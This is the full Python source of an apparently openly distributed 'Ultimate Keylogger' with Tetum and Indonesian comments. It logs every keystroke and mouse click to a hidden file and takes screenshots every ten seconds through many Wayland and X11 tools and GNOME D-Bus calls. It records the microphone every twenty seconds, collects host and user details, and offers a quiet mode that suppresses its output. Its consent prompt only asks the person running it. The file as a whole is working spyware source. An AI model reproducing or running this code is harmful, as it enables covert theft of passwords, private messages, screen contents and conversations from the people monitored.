#!/usr/bin/env python3
"""
ADVANCED KEYLOGGER WITH SCREENSHOT & AUDIO
Fixed version — works on Wayland AND X11, GNOME/KDE/wlroots

KEYLOGGER AVANSADU HO SCREENSHOT & AUDIO
Versaun korrigidu — funciona iha Wayland NO X11, GNOME/KDE/wlroots
"""

import os
import sys
import time
import shutil
import signal
import socket
import getpass
import logging
import platform
import threading
import subprocess
from logging.handlers import RotatingFileHandler
from datetime import datetime

try:
    from pynput import keyboard, mouse
    PYNPUT_AVAILABLE = True
except ImportError:
    PYNPUT_AVAILABLE = False


# ============================================================
# MÓDULU OPSIONÁL SIRA
# ============================================================

# Screenshot: koko backend balun (Wayland & X11)
# Screenshot: coba beberapa backend (Wayland & X11)
SCREENSHOT_BACKEND = None
try:
    from PIL import ImageGrab
    SCREENSHOT_BACKEND = "pillow"
except ImportError:
    pass

if SCREENSHOT_BACKEND is None:
    try:
        import pyscreenshot
        SCREENSHOT_BACKEND = "pyscreenshot"
    except ImportError:
        pass

if SCREENSHOT_BACKEND is None:
    try:
        import mss
        SCREENSHOT_BACKEND = "mss"
    except ImportError:
        pass

SCREENSHOT_AVAILABLE = SCREENSHOT_BACKEND is not None

# Áudiu
try:
    import sounddevice as sd
    import wave
    AUDIO_AVAILABLE = True
except ImportError:
    AUDIO_AVAILABLE = False


# ============================================================
# KONFIGURASAUN GLOBAL
# ============================================================
OUTPUT_DIR_NAME = "keylogger_captures"
INTERNAL_LOG_NAME = "run.log"
INTERNAL_LOG_MAX_BYTES = 2 * 1024 * 1024  # 2 MB
INTERNAL_LOG_BACKUPS = 3
DISK_MIN_FREE_BYTES = 50 * 1024 * 1024  # 50 MB
SCREENSHOT_INTERVAL = 10  # detik
AUDIO_INTERVAL = 20  # detik
AUDIO_DURATION = 5  # detik
AUDIO_SAMPLERATE = 44100

QUIET_MODE = "--quiet" in sys.argv or "-q" in sys.argv


# ============================================================
# LOGGING INTERNAL
# ============================================================
def setup_internal_logger(output_dir):
    """Logger internal ke file run.log (rotating)."""
    os.makedirs(output_dir, exist_ok=True)
    log_path = os.path.join(output_dir, INTERNAL_LOG_NAME)

    logger = logging.getLogger("keylogger")
    logger.setLevel(logging.DEBUG)
    logger.handlers.clear()

    handler = RotatingFileHandler(
        log_path, maxBytes=INTERNAL_LOG_MAX_BYTES,
        backupCount=INTERNAL_LOG_BACKUPS, encoding="utf-8",
    )
    fmt = logging.Formatter(
        "%(asctime)s [%(levelname)s] %(message)s",
        datefmt="%Y-%m-%d %H:%M:%S",
    )
    handler.setFormatter(fmt)
    logger.addHandler(handler)
    logger.propagate = False
    return logger


def info(msg):
    if not QUIET_MODE:
        print(msg)


def error(msg):
    print(msg)
    try:
        logging.getLogger("keylogger").error(msg)
    except Exception:
        pass


def warn(msg):
    if not QUIET_MODE:
        print(msg)
    try:
        logging.getLogger("keylogger").warning(msg)
    except Exception:
        pass


# ============================================================
# DETEKSAUN SESAUN / DESKTOP / BACKEND
# ============================================================
def detect_session_type():
    xdg = os.environ.get("XDG_SESSION_TYPE", "").lower()
    if xdg in ("wayland", "x11"):
        return xdg
    if os.environ.get("WAYLAND_DISPLAY"):
        return "wayland"
    if os.environ.get("DISPLAY"):
        return "x11"
    return "unknown"


def detect_desktop_environment():
    """Deteksi DE: GNOME, KDE, wlroots-based, dll."""
    de = os.environ.get("XDG_CURRENT_DESKTOP", "") or ""
    de_lower = de.lower()
    if "gnome" in de_lower:
        return "gnome"
    if "kde" in de_lower or "plasma" in de_lower:
        return "kde"
    if "sway" in de_lower or "wlroots" in de_lower or "hyprland" in de_lower:
        return "wlroots"
    if "xfce" in de_lower:
        return "xfce"
    if "mate" in de_lower:
        return "mate"
    if "cinnamon" in de_lower:
        return "cinnamon"
    return de_lower or "unknown"


def detect_compositor():
    if os.environ.get("WAYLAND_DISPLAY"):
        return detect_desktop_environment() or "wayland"
    return "x11"


def tool_available(name):
    return shutil.which(name) is not None


def list_available_screenshot_tools():
    tools = []
    for name in ("gnome-screenshot", "grim", "spectacle",
                 "scrot", "import", "flameshot", "maim"):
        if tool_available(name):
            tools.append(name)
    return tools


def get_free_disk_bytes(path):
    try:
        return shutil.disk_usage(path).free
    except Exception:
        return 0


def timestamp_ms():
    return datetime.now().strftime("%Y%m%d_%H%M%S_%f")[:-3]


# ============================================================
# KLASE PRINSIPÁL
# ============================================================
class UltimateKeylogger:
    def __init__(self):
        self.log = ""
        self.screenshot_count = 0
        self.audio_count = 0
        self.screenshot_warnings = 0
        self.screenshot_failures = 0
        self.audio_failures = 0
        self.is_running = True
        self._ctrl_pressed = False
        self._file_lock = threading.Lock()
        self.start_time = time.time()
        self.session_type = detect_session_type()
        self.desktop_env = detect_desktop_environment()
        self.compositor = detect_compositor()
        self.screenshot_tools = list_available_screenshot_tools()
        self.last_used_tool = None

        # Folder output
        self.output_dir = os.path.abspath(OUTPUT_DIR_NAME)
        try:
            os.makedirs(self.output_dir, exist_ok=True)
        except Exception as e:
            print(f"[-] La bele kria folder output: {e}")
            sys.exit(1)

        # Logger internal
        self.logger = setup_internal_logger(self.output_dir)
        self.logger.info("=== Session start ===")
        self.logger.info(f"Session type: {self.session_type}")
        self.logger.info(f"Desktop env: {self.desktop_env}")
        self.logger.info(f"Compositor: {self.compositor}")
        self.logger.info(f"Screenshot backend: {SCREENSHOT_BACKEND}")
        self.logger.info(f"Screenshot tools: {self.screenshot_tools}")

        # Arkivu log sesaun
        session_stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.session_file = os.path.join(
            self.output_dir, f"keys_session_{session_stamp}.txt"
        )
        try:
            with open(self.session_file, "a", encoding="utf-8") as f:
                f.write(f"Session start: {session_stamp}\n")
                f.write(f"Session type: {self.session_type}\n")
                f.write(f"Desktop env: {self.desktop_env}\n")
                f.write(f"Compositor: {self.compositor}\n")
        except Exception as e:
            print(f"[-] La bele hakerek arkivu sesaun: {e}")
            sys.exit(1)

        # Informasaun sistema
        self.system_info = self.get_system_info()

        # Banner info
        print("\n" + "=" * 60)
        print("ULTIMATE KEYLOGGER v4.3")
        print("=" * 60)
        print(f"Hostname  : {self.system_info['hostname']}")
        print(f"IP        : {self.system_info['ip']}")
        print(f"OS        : {self.system_info['system']}")
        print(f"Platform  : {self.system_info['platform']}")
        print(f"User      : {self.system_info['username']}")
        print(f"Sesaun    : {self.session_type.upper()}")
        print(f"Desktop   : {self.desktop_env.upper()}")
        print(f"Compositor: {self.compositor}")
        print(f"Screenshot backend: {SCREENSHOT_BACKEND if SCREENSHOT_AVAILABLE else 'DESATIVADU'}")
        print(f"Screenshot tools  : {', '.join(self.screenshot_tools) if self.screenshot_tools else 'la iha'}")
        print(f"Áudiu              : {'ATIVADU' if AUDIO_AVAILABLE else 'DESATIVADU'}")
        print(f"Output    : {self.output_dir}")
        print(f"Internal log: {os.path.join(self.output_dir, INTERNAL_LOG_NAME)}")
        print("=" * 60)
        print("[i] Ketikan la hatudu iha terminal — rai de'it iha arkivu.")
        print("[i] Ketikan tidak ditampilkan di terminal — hanya disimpan ke file.")
        if QUIET_MODE:
            print("[i] QUIET MODE aktif — status disembunyikan.")

    # --------------------------------------------------------
    def get_system_info(self):
        hostname = "unknown"
        ip = "unknown"
        try:
            hostname = socket.gethostname()
        except Exception:
            pass
        try:
            ip = socket.gethostbyname(hostname)
        except Exception:
            try:
                ip = socket.gethostbyname("localhost")
            except Exception:
                ip = "127.0.0.1"

        try:
            username = getpass.getuser()
        except Exception:
            username = "Unknown"

        return {
            "hostname": hostname,
            "ip": ip,
            "platform": platform.platform(),
            "system": platform.system(),
            "username": username,
        }

    # --------------------------------------------------------
    def _write_to_log(self, text):
        with self._file_lock:
            self.log += text
            try:
                with open(self.session_file, "a", encoding="utf-8") as f:
                    f.write(text)
            except Exception as e:
                self.logger.error(f"Write log error: {e}")

    # --------------------------------------------------------
    def on_key_press(self, key):
        try:
            if key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
                self._ctrl_pressed = True
                return
            if (self._ctrl_pressed
                    and getattr(key, "char", None) in ("c", "C", "\x03")):
                print("\n\n[!] Ctrl+C detetadu — hapara programa...")
                self.logger.info("Ctrl+C detected — stopping.")
                self.is_running = False
                return False
        except Exception:
            pass

        try:
            key_str = key.char
        except AttributeError:
            if key == keyboard.Key.space:
                key_str = " "
            elif key == keyboard.Key.enter:
                key_str = "\n"
            elif key == keyboard.Key.backspace:
                key_str = "[BS]"
            elif key == keyboard.Key.tab:
                key_str = "[TAB]"
            elif key == keyboard.Key.esc:
                key_str = "[ESC]"
            elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
                key_str = "[CTRL]"
            elif key == keyboard.Key.shift or key == keyboard.Key.shift_r:
                key_str = "[SHIFT]"
            elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
                key_str = "[ALT]"
            else:
                key_str = f"[{key}]"

        # Ketikan LA hatudu iha terminal — rai de'it iha arkivu
        self._write_to_log(key_str)

    # --------------------------------------------------------
    def on_key_release(self, key):
        try:
            if key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
                self._ctrl_pressed = False
        except Exception:
            pass

    # --------------------------------------------------------
    def on_mouse_click(self, x, y, button, pressed):
        if pressed:
            click_log = f"\n[MOUSE] {button} at ({x}, {y})"
            self._write_to_log(click_log)

    # --------------------------------------------------------
    def _run_capture_command(self, cmd, out_path, timeout=10):
        try:
            result = subprocess.run(
                cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                timeout=timeout,
            )
            if os.path.exists(out_path) and os.path.getsize(out_path) > 0:
                return True
            if result.returncode == 0 and os.path.exists(out_path):
                return True
            return False
        except Exception as e:
            self.logger.debug(f"Capture cmd failed {cmd}: {e}")
            return False

    def _grab_with_tool(self, out_path):
        de = self.desktop_env
        sess = self.session_type

        # GNOME (Wayland atau X11)
        if de == "gnome" or self.compositor == "gnome":
            if tool_available("gnome-screenshot"):
                if self._run_capture_command(
                    ["gnome-screenshot", "-f", out_path], out_path
                ):
                    return "gnome-screenshot"
            if self._gnome_portal_screenshot(out_path):
                return "gnome-shell-portal"
            if self._freedesktop_portal_screenshot(out_path):
                return "freedesktop-portal"

        # wlroots (Sway/Hyprland) di Wayland
        if sess == "wayland" and de in ("sway", "wlroots", "hyprland"):
            if tool_available("grim"):
                if self._run_capture_command(["grim", out_path], out_path):
                    return "grim"

        # KDE / Plasma
        if de == "kde":
            if tool_available("spectacle"):
                if self._run_capture_command(
                    ["spectacle", "-b", "-n", "-o", out_path], out_path
                ):
                    return "spectacle"

        # X11 generik
        if sess == "x11":
            if tool_available("scrot"):
                if self._run_capture_command(
                    ["scrot", "-o", out_path], out_path
                ):
                    return "scrot"
            if tool_available("import"):
                if self._run_capture_command(
                    ["import", "-window", "root", out_path], out_path
                ):
                    return "imagemagick-import"
            if tool_available("maim"):
                if self._run_capture_command(["maim", out_path], out_path):
                    return "maim"

        # Fallback: grim jika ada
        if sess == "wayland" and tool_available("grim"):
            if self._run_capture_command(["grim", out_path], out_path):
                return "grim"

        # Fallback X11
        if sess == "x11":
            if tool_available("scrot"):
                if self._run_capture_command(
                    ["scrot", "-o", out_path], out_path
                ):
                    return "scrot"
            if tool_available("import"):
                if self._run_capture_command(
                    ["import", "-window", "root", out_path], out_path
                ):
                    return "imagemagick-import"

        return None

    def _gnome_portal_screenshot(self, out_path):
        if not tool_available("gdbus"):
            return False
        try:
            result = subprocess.run(
                [
                    "gdbus", "call", "--session",
                    "--dest", "org.gnome.Shell.Screenshot",
                    "--object-path", "/org/gnome/Shell/Screenshot",
                    "--method", "org.gnome.Shell.Screenshot.Screenshot",
                    "false", "false", out_path,
                ],
                stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                timeout=10,
            )
            if (result.returncode == 0
                    and os.path.exists(out_path)
                    and os.path.getsize(out_path) > 0):
                return True
        except Exception as e:
            self.logger.debug(f"GNOME portal failed: {e}")
        return False

    def _freedesktop_portal_screenshot(self, out_path):
        """Coba org.freedesktop.portal.Screenshot (Flatpak/GNOME modern)."""
        if not tool_available("gdbus"):
            return False
        try:
            result = subprocess.run(
                [
                    "gdbus", "call", "--session",
                    "--dest", "org.freedesktop.portal.Desktop",
                    "--object-path", "/org/freedesktop/portal/desktop",
                    "--method", "org.freedesktop.portal.Screenshot.Screenshot",
                    "", "{}",
                ],
                stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                timeout=10,
            )
            if result.returncode == 0:
                self.logger.debug("freedesktop portal invoked (async uri)")
        except Exception as e:
            self.logger.debug(f"freedesktop portal failed: {e}")
        return False

    # --------------------------------------------------------
    def _grab_with_python_backend(self):
        if SCREENSHOT_BACKEND == "pillow":
            from PIL import ImageGrab
            return ImageGrab.grab()
        elif SCREENSHOT_BACKEND == "pyscreenshot":
            import pyscreenshot
            return pyscreenshot.grab()
        elif SCREENSHOT_BACKEND == "mss":
            import mss
            with mss.mss() as sct:
                monitor = sct.monitors[1]
                shot = sct.grab(monitor)
                from PIL import Image
                return Image.frombytes("RGB", shot.size, shot.rgb)
        return None

    @staticmethod
    def _is_black(img, threshold=4):
        try:
            gray = img.convert("L")
            hist = gray.histogram()
            total = sum(hist)
            if total == 0:
                return True
            dark = sum(hist[:threshold])
            return dark / total > 0.99
        except Exception:
            return False

    def _disk_ok(self):
        free = get_free_disk_bytes(self.output_dir)
        if free < DISK_MIN_FREE_BYTES:
            warn(
                f"[!] Disk hampir penuh ({free // (1024*1024)} MB tersisa) "
                f"— screenshot/audio dijeda."
            )
            self.logger.warning(f"Disk low: {free} bytes free")
            return False
        return True

    def take_screenshot(self):
        if not self._disk_ok():
            return None

        self.screenshot_count += 1
        filename = os.path.join(
            self.output_dir, f"screen_{timestamp_ms()}.png"
        )
        used_tool = None

        # 1) Tool eksternal
        if self.screenshot_tools:
            used_tool = self._grab_with_tool(filename)
            if used_tool and os.path.exists(filename):
                self.last_used_tool = used_tool
                try:
                    from PIL import Image
                    with Image.open(filename) as img:
                        if self._is_black(img):
                            self.screenshot_warnings += 1
                            warn(
                                f"[!] Screenshot metan detetadu "
                                f"({self.session_type}/{self.desktop_env}) "
                                f"via '{used_tool}'. Avisu #{self.screenshot_warnings}"
                            )
                            self.logger.warning(
                                f"Black screenshot via {used_tool}"
                            )
                        else:
                            info(f"[✓] Screenshot rai ona: {filename} (via {used_tool})")
                            self.logger.info(f"Screenshot ok via {used_tool}")
                            return filename
                except Exception:
                    info(f"[✓] Screenshot rai ona: {filename} (via {used_tool})")
                    return filename

        # 2) Backend Python
        if SCREENSHOT_AVAILABLE:
            try:
                img = self._grab_with_python_backend()
                if img is not None:
                    if self._is_black(img):
                        self.screenshot_warnings += 1
                        warn(
                            f"[!] Screenshot metan detetadu "
                            f"({self.session_type}/{self.desktop_env}) "
                            f"via backend '{SCREENSHOT_BACKEND}'. "
                            f"Avisu #{self.screenshot_warnings}"
                        )
                    img.save(filename)
                    self.last_used_tool = SCREENSHOT_BACKEND
                    info(f"[✓] Screenshot rai ona: {filename} (via {SCREENSHOT_BACKEND})")
                    self.logger.info(f"Screenshot ok via {SCREENSHOT_BACKEND}")
                    return filename
            except Exception as e:
                self.screenshot_failures += 1
                error(f"[-] Erru screenshot backend Python: {e}")
                self.logger.error(f"Screenshot backend error: {e}")

        # 3) Gagal semua
        self.screenshot_failures += 1
        error("[-] Screenshot falha: la iha tool/backend ne'ebé servisu.")
        if self.session_type == "wayland" and self.desktop_env == "gnome":
            warn(
                "[i] Dica GNOME Wayland: instala 'gnome-screenshot' "
                "ka ativa portal Screenshot iha Settings → Privacy."
            )
        self.logger.warning("Screenshot failed on all backends.")
        return None

    # --------------------------------------------------------
    def record_audio(self, duration=AUDIO_DURATION):
        if not AUDIO_AVAILABLE:
            return None
        if not self._disk_ok():
            return None

        try:
            self.audio_count += 1
            filename = os.path.join(
                self.output_dir, f"audio_{timestamp_ms()}.wav"
            )

            try:
                device_info = sd.query_devices(kind="input")
                max_channels = int(device_info.get("max_input_channels", 1))
            except Exception:
                max_channels = 1
            channels = 2 if max_channels >= 2 else 1

            info(f"[*] Gravasaun {duration}s audiu ({channels}ch)...")

            recording = sd.rec(
                int(duration * AUDIO_SAMPLERATE),
                samplerate=AUDIO_SAMPLERATE,
                channels=channels,
            )
            sd.wait()

            with wave.open(filename, "wb") as wav:
                wav.setnchannels(channels)
                wav.setsampwidth(2)
                wav.setframerate(AUDIO_SAMPLERATE)
                wav.writeframes(recording.tobytes())

            info(f"[✓] Áudiu rai ona: {filename}")
            self.logger.info(f"Audio saved: {filename}")
            return filename

        except Exception as e:
            self.audio_failures += 1
            error(f"[-] Erru audiu: {e}")
            self.logger.error(f"Audio error: {e}")
            return None

    # --------------------------------------------------------
    def background_tasks(self):
        last_screenshot = time.time()
        last_audio = time.time()

        while self.is_running:
            current = time.time()

            if current - last_screenshot >= SCREENSHOT_INTERVAL:
                try:
                    self.take_screenshot()
                except Exception as e:
                    self.logger.error(f"bg screenshot error: {e}")
                last_screenshot = time.time()

            if current - last_audio >= AUDIO_INTERVAL:
                try:
                    self.record_audio(AUDIO_DURATION)
                except Exception as e:
                    self.logger.error(f"bg audio error: {e}")
                last_audio = time.time()

            time.sleep(1)

    # --------------------------------------------------------
    def _finalize_log(self):
        try:
            with self._file_lock:
                with open(self.session_file, "a", encoding="utf-8") as f:
                    f.write(
                        f"\nSession end: "
                        f"{datetime.now().strftime('%Y%m%d_%H%M%S')}\n"
                    )
            self.logger.info("=== Session end ===")
        except Exception:
            pass

    def _dir_total_size(self):
        total = 0
        try:
            for name in os.listdir(self.output_dir):
                p = os.path.join(self.output_dir, name)
                if os.path.isfile(p):
                    total += os.path.getsize(p)
        except Exception:
            pass
        return total

    def _print_summary(self):
        print("\n" + "=" * 50)
        print("SUMÁRIU SESAUN:")
        print("=" * 50)
        print(f"• Durasaun      : {time.time() - self.start_time:.1f}s")
        print(f"• Tipu sesaun   : {self.session_type}")
        print(f"• Desktop env   : {self.desktop_env}")
        print(f"• Compositor    : {self.compositor}")
        print(f"• Screenshot    : {self.screenshot_count} "
              f"(metan: {self.screenshot_warnings}, "
              f"falha: {self.screenshot_failures})")
        print(f"• Áudiu         : {self.audio_count} "
              f"(falha: {self.audio_failures})")
        print(f"• Tool terakhir : {self.last_used_tool or 'la iha'}")
        print(f"• Total folder  : {self._dir_total_size() // 1024} KB")
        print(f"• Folder output : {self.output_dir}")
        print(f"• Log keyboard  : {self.session_file}")
        print(f"• Log internal  : {os.path.join(self.output_dir, INTERNAL_LOG_NAME)}")

        print("\n• Arkivu sira ne'ebé kria:")
        try:
            files = sorted(os.listdir(self.output_dir))
        except Exception:
            files = []
        for file in files:
            try:
                size = os.path.getsize(
                    os.path.join(self.output_dir, file)
                )
                print(f"  - {file} ({size} bytes)")
            except Exception:
                print(f"  - {file} (?)")

        print("\n[✓] Keylogger para ho susesu!")
        print("=" * 50)

    # --------------------------------------------------------
    def run(self):
        if not PYNPUT_AVAILABLE:
            error("[-] Módulu 'pynput' la disponível. La bele hahú.")
            sys.exit(1)

        def _signal_handler(signum, frame):
            name = "SIGINT" if signum == signal.SIGINT else "SIGTERM"
            print(f"\n\n[!] {name} simu — hapara programa...")
            self.logger.info(f"{name} received — stopping.")
            self.is_running = False

        try:
            signal.signal(signal.SIGINT, _signal_handler)
            signal.signal(signal.SIGTERM, _signal_handler)
        except Exception:
            pass

        info("\n[*] Hahú monitorizasaun...")
        info("[*] Hanehan Ctrl+C atu para\n")

        info("[*] Kapasidade sira teste nian...")
        self.take_screenshot()
        self.record_audio(2)
        info("[*] Teste sira kompletu ona. Monitorizasaun ativu!\n")

        bg_thread = threading.Thread(
            target=self.background_tasks, daemon=True
        )
        bg_thread.start()

        try:
            with keyboard.Listener(
                on_press=self.on_key_press,
                on_release=self.on_key_release,
            ) as k_listener:
                with mouse.Listener(
                    on_click=self.on_mouse_click
                ) as m_listener:
                    while self.is_running:
                        time.sleep(1)
                    k_listener.stop()
                    m_listener.stop()
        except KeyboardInterrupt:
            print("\n\n[!] Programa hapara husi utilizador...")
            self.is_running = False
        except Exception as e:
            error(f"\n[-] Erru iha listener: {e}")
            self.logger.error(f"Listener error: {e}")
            self.is_running = False

        # Tunggu background thread sebentar
        self.is_running = False
        bg_thread.join(timeout=3)

        self._finalize_log()
        self._print_summary()


# ============================================================
# KOR ANSI
# ============================================================
BLUE_BRIGHT = "\033[94m"
CYAN_BRIGHT = "\033[96m"
WHITE_BRIGHT = "\033[97m"
MAGENTA_BRIGHT = "\033[95m"
BOLD = "\033[1m"
DIM = "\033[2m"
RESET = "\033[0m"

if not sys.stdout.isatty():
    BLUE_BRIGHT = ""
    CYAN_BRIGHT = ""
    WHITE_BRIGHT = ""
    MAGENTA_BRIGHT = ""
    BOLD = ""
    DIM = ""
    RESET = ""


# ============================================================
# BANNER & KREDIT
# ============================================================
BANNER_ART = r"""
   ██████   ███   █████                      █████                   █████
   ███░░███ ░░░   ░░███                      ░░███                   ░░███
  ░███ ░░░  ████  ███████    ██████   ██████  ░███████   █████ █████ ███████
 ███████   ░░███ ░░░███░    ███░░███ ███░░███ ░███░░███ ░░███ ░░███ ░░░███░
░░░███░     ░███   ░███    ░███████ ░███ ░░░  ░███ ░███  ░░░█████░    ░███
  ░███      ░███   ░███ ███░███░░░  ░███  ███ ░███ ░███   ███░░░███   ░███ ███
  █████     █████  ░░█████ ░░██████ ░░██████  ████ █████ █████ █████  ░░█████
 ░░░░░     ░░░░░    ░░░░░   ░░░░░░   ░░░░░░  ░░░░ ░░░░░ ░░░░░ ░░░░░    ░░░░░
"""


def _decor_line(char="─", width=78, color=BLUE_BRIGHT):
    return f"{color}{char * width}{RESET}"


def _credit_box():
    """Kotak kredit Creator & Contributor (hanya dua baris)."""
    width = 58
    top    = f"{BLUE_BRIGHT}╔{'═' * width}╗{RESET}"
    bottom = f"{BLUE_BRIGHT}╚{'═' * width}╝{RESET}"
    sep    = f"{CYAN_BRIGHT}╟{'─' * width}╢{RESET}"

    label_creator = "◆ CREATOR      : SH4DOWN1GHT"
    label_contrib = "◆ CONTRIBUTOR  : Mr-Ochobot"

    line1 = (
        f"{BLUE_BRIGHT}║{RESET}"
        f"{' ' * 4}"
        f"{CYAN_BRIGHT}{BOLD}◆ CREATOR      {RESET}"
        f"{WHITE_BRIGHT}{BOLD}: SH4DOWN1GHT{RESET}"
        f"{' ' * (width - 4 - len(label_creator))}"
        f"{BLUE_BRIGHT}║{RESET}"
    )
    line2 = (
        f"{BLUE_BRIGHT}║{RESET}"
        f"{' ' * 4}"
        f"{MAGENTA_BRIGHT}{BOLD}◆ CONTRIBUTOR  {RESET}"
        f"{WHITE_BRIGHT}{BOLD}: Mr-Ochobot{RESET}"
        f"{' ' * (width - 4 - len(label_contrib))}"
        f"{BLUE_BRIGHT}║{RESET}"
    )

    return "\n".join([top, line1, sep, line2, bottom])


def print_header():
    os.system("clear")
    print()
    print(f"{BLUE_BRIGHT}{BOLD}{BANNER_ART}{RESET}")
    print(_decor_line("═", 78, BLUE_BRIGHT))
    print(f"{CYAN_BRIGHT}{BOLD}            ULTIMATE KEYLOGGER  ·  ADVANCED EDITION{RESET}")
    print(_decor_line("═", 78, BLUE_BRIGHT))
    print()
    print(_credit_box())
    print()


def parse_consent(text):
    t = text.strip().lower()
    return t in ("sim", "s", "yes", "y")


def main():
    print_header()

    try:
        consent = input(
            f"{CYAN_BRIGHT}{BOLD}  Ita-boot komprende no konkorda? (sim/lae): {RESET}"
        )
    except (EOFError, KeyboardInterrupt):
        print(f"\n{RESET}[✗] Operasaun kanseladu.")
        sys.exit(0)

    if not parse_consent(consent):
        print(f"\n[✗] Operasaun kanseladu.")
        sys.exit(0)

    keylogger = UltimateKeylogger()
    keylogger.start_time = time.time()
    keylogger.run()


if __name__ == "__main__":
    missing = []
    if not PYNPUT_AVAILABLE:
        missing.append("pynput")
    if not SCREENSHOT_AVAILABLE:
        missing.append("pillow")
    if not AUDIO_AVAILABLE:
        missing.append("sounddevice")

    if missing:
        print(f"[!] Módulu falta: {', '.join(missing)}")
        print(
            f"    Instala ho: "
            f"{sys.executable} -m pip install " + " ".join(missing)
        )
        if not PYNPUT_AVAILABLE:
            print("[-] 'pynput' obrigatóriu. Programa la bele hala'o.")
            sys.exit(1)

    main()



